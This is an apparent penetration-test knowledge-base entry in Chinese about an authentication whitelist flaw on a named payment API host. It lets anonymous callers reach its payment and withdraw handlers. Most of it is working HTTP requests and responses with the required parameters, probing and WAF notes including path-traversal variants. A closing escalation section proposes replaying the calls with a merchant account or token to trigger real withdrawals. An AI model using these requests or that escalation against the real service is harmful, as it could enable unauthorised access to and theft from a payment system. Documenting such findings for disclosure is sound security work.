# Open-Server /open/api/** 鉴权白名单过宽 → 匿名直达 payment/withdraw 资金处理器

## 结论

前置网关把 `/api/**` 整体排除在 Spring Security 之外（白名单），任何匿名者可直接调用
`POST /open/api/payment` 与 `POST /open/api/withdraw`：

- `payment` 推进到「商户UID错误」；
- `withdraw` 在提交 `amount + timestamp + address` 后越过全部参数校验并进入下发逻辑
  （返回「接口下发失败」），目标地址字段被证实为 `address`（即匿名者已可提交收款地址），
  仅因缺少商户身份/通道配置而在内部下发阶段失败（**fails closed**）。

定性：鉴权覆盖缺陷（whitelist 过宽），影响资金面可用性/逻辑正确性；**未完成真实资金动作**，
不得写成「资金可被提走」。

> 同主机 Swagger 索引与三组命名空间（Open-Server / Member-Auth / Client-Server）见 kb#39510。

## 前置

- 无需任何账号 / token / Cookie。
- `timestamp` 必须为当前时间的 13 位毫秒（时效窗口很短，过期返回「请求失效」）。
- 直连：`curl --noproxy '*'`（本地代理对这类目标常 502；requests 用 `trust_env=False`）。

## 步骤

### 1) 确认命名空间与前缀

```
GET /swagger-resources HTTP/1.1
Host: api.hdpay.app
User-Agent: <浏览器 UA>
```

→ `200`, 335B:
```json
[{"name":"Open-Server","url":"/open/v2/api-docs"},
 {"name":"Member-Auth","url":"/9991b68/v2/api-docs"},
 {"name":"Client-Server-<rand>","url":"/<rand>/v2/api-docs"}]
```
Open-Server 的路径前缀即 `/open`。

### 2) 对照：默认安全链兜底 vs 白名单放行

```
GET /open/zznotexist   → 401 {"status":401,"error":"Unauthorized","path":"/zznotexist"} + WWW-Authenticate: Basic realm="Realm"
GET /open/api          → 404 {"status":404,"error":"Not Found","message":"No message available","path":"/api"}
```

`path` 显示为 `/api` ⇒ 网关已剥离 `/open` 前缀，且 `/api/**` 被白名单放行到下游。

### 3) withdraw 参数面

```
GET /open/api/withdraw
→ 500 {"code":500,"message":"该方法不支持GET请求方法"}        # 真实业务 handler

POST /open/api/withdraw   Content-Type: application/json
{"amount":"0","timestamp":"<13位当前毫秒>"}
→ 400 {"code":500,"message":"接口下发失败，会员地址不能为空"}   # 进入参数校验，暴露必填字段

POST /open/api/withdraw   Content-Type: application/json
{"amount":"0","timestamp":"<13位当前毫秒>","address":"<示例链地址>"}
→ 500 {"code":500,"message":"接口下发失败"}                     # 越过参数校验，进入下发；无商户身份 fail-closed
```

### 4) payment

```
POST /open/api/payment   Content-Type: application/json
{"amount":"0","timestamp":"<13位当前毫秒>"}
→ 500 {"code":500,"message":"支付下单失败，商户UID错误"}

# 商户 UID 疑似来自 Bearer token claims：
Authorization: Bearer <任意值> → 401 {"code":500,"message":"访问令牌不合法"}
```

## 判据

- 无 Authorization 时 `withdraw` 返回**业务语义**（「会员地址不能为空」/「接口下发失败」）
  而不是 `401` ⇒ 白名单绕过成立。
- `GET /open/api/withdraw` 回「不支持 GET」⇒ 命中的是真实 controller，不是 SPA/兜底。
- 证伪条件：完全无 Authorization 时 `POST /open/api/withdraw` 返回 `401`，或 amount+timestamp
  后不出现「会员地址不能为空」而直接 `401` ⇒ 本判定不成立（安全链已收口）。

## 围栏与失败原因

| 现象 | 含义/处理 |
|---|---|
| `/actuator`、`/druid`、`/im-admin`、`/system/user/list` → 500「未找到该资源」 | 该前置无这些路由，别据此判"无漏洞" |
| `/open/api/../wallet/list` 等穿越变体 → 阿里云 WAF 405 页 | 边缘拦截，未触达应用层 |
| 返回「请求失效」 | timestamp 非当前 13 位毫秒 |
| 一直 fail-closed | 缺商户凭据/通道配置；真实资金动作需要商户身份，属另一攻击面 |

## 升级路径

- 拿到商户账号或 Bearer token 后，用同一 `/open/api/**` 通道重放 payment/withdraw，
  观察是否进入真实下单/下发。
- 检查其余被 `/api/**` 白名单覆盖的 handler（从 `/open/v2/api-docs` 取完整 path 清单，若可读）。